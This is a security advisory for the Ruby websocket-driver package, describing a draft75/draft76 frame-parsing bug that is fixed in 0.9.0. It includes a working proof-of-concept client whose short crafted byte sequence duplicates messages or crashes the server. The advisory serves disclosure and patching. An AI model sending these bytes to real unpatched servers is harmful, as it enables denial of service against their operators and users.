---
id: "ghsa-pf93-24xc-xgxc"
title: "GHSA-pf93-24xc-xgxc: websocket-driver: Message corruption and denial of service triggered by crafted client message"
aliases:
  - "GHSA-pf93-24xc-xgxc"
  - "CVE-2026-140016"
order: 79738798
ghsa:
  id: "GHSA-pf93-24xc-xgxc"
  severity: "CRITICAL"
  published: "2026-12-01T18:21:15Z"
  modified: "2026-12-01T18:21:15Z"
  ecosystems:
    - "RubyGems"
  packages:
    - "websocket-driver"
  cwes:
    - "CWE-248"
    - "CWE-456"
---

# GHSA-pf93-24xc-xgxc: websocket-driver: Message corruption and denial of service triggered by crafted client message

| Field | Value |
| --- | --- |
| Advisory | GHSA-pf93-24xc-xgxc |
| Aliases | CVE-2026-140016 |
| GitHub severity | CRITICAL |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:H` |
| Weaknesses | [CWE-248](https://cwe.mitre.org/data/definitions/248.html), [CWE-456](https://cwe.mitre.org/data/definitions/456.html) |
| Published | 2026-12-01T18:21:15Z |
| Modified | 2026-12-01T18:21:15Z |
| Reviewed by GitHub | 2026-12-01T18:21:15Z |
| Published by NVD | 2026-11-30T22:17:31Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| RubyGems | websocket-driver | introduced 0, fixed 0.9.0 |  |

## Details

##### Summary

An unauthenticated remote client can trigger message corruption and denial of service by starting a draft75 or draft76 WebSocket connection and sending a brief sequence of bytes. The byte sequence is parsed incorrectly and can lead to duplicate messages or server crash.

##### Details

The `websocket-driver` library supports earlier versions of the WebSocket protocol from before the RFC was standardised, particularly the `draft75` and `draft76` versions. There is a bug in the parsing of messages in these versions that can lead to the server duplicating received messages or crashing when a client sends a specific sequence of bytes over a connection being handled by this parser. No special conditions are required and the input message that triggers this behaviour is very short, so an attacker can easily crash a remote server.

To mitigate this, the parser bug has been fixed, and support for draft protocol versions has been disabled by default. Servers wanting to continue to support these versions need to pass the option `allow_drafts: true` when creating a driver instance.

##### Proof of concept

Given a server using `websocket-driver` to handle WebSocket connections:

```rb
require 'eventmachine'
require 'websocket/driver'

module Connection
  def initialize
    @driver = WebSocket::Driver.server(self)

    @driver.on(:connect) { |ev| @driver.start if WebSocket::Driver.websocket? @driver.env }
    @driver.on(:close)   { |ev| close_connection_after_writing }
    @driver.on(:message) { |ev| p [:msg, ev.data] }
  end

  def receive_data(data)
    @driver.parse(data)
  end

  def write(data)
    send_data(data)
  end
end

EM.run {
  EM.start_server('127.0.0.1', 8000, Connection)
}
```

A client can connect and send a set of headers that will pass as a draft75 handshake, followed by two message frames:

```rb
require 'eventmachine'
require 'uri'

module Connection
  def connection_completed
    send_data [
      'GET / HTTP/1.1',
      'Host: 127.0.0.1:8000',
      'Connection: upgrade',
      'Upgrade: websocket',
      '', ''
    ].join("\r\n")

    send_data [0x00, 0x48, 0x69, 0xff].pack('C*')
    send_data [0x80, 0x01, 0xff].pack('C*')
  end
end

EM.run {
  url = 'ws://127.0.0.1:8000/'
  uri = URI.parse(url)

  EM.connect(uri.host, uri.port, Connection)
}
```

This client will cause the server to emit the message `Hi` twice when it was only sent once. If the first frame is omitted and the client sends only `80 01 ff`, then the server crashes.

After upgrading to a patched version, both these situations are handled correctly if `allow_drafts: true` is set. If it is not set then the connection is rejected as a bad request.

##### Impact

Users running a server using `websocket-driver` to handle WebSocket connections are vulnerable to denial of service triggered by a single frame sent by an unauthenticated client. The only known mitigation is to upgrade to a patched release.

## References

- WEB: <https://github.com/faye/websocket-driver-ruby/security/advisories/GHSA-pf93-24xc-xgxc>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-140016>
- WEB: <https://github.com/faye/websocket-driver-ruby/commit/20603e3dc87f11ab91c9519f625d9b3bdc1e6b7f>
- WEB: <https://github.com/faye/websocket-driver-ruby/commit/d2152940fae66b9093db93256db7ebff0b70247e>
- PACKAGE: <https://github.com/faye/websocket-driver-ruby>
- WEB: <https://github.com/faye/websocket-driver-ruby/releases/tag/0.9.0>
- WEB: <https://github.com/rubysec/ruby-advisory-db/blob/master/gems/websocket-driver/GHSA-pf93-24xc-xgxc.yml>
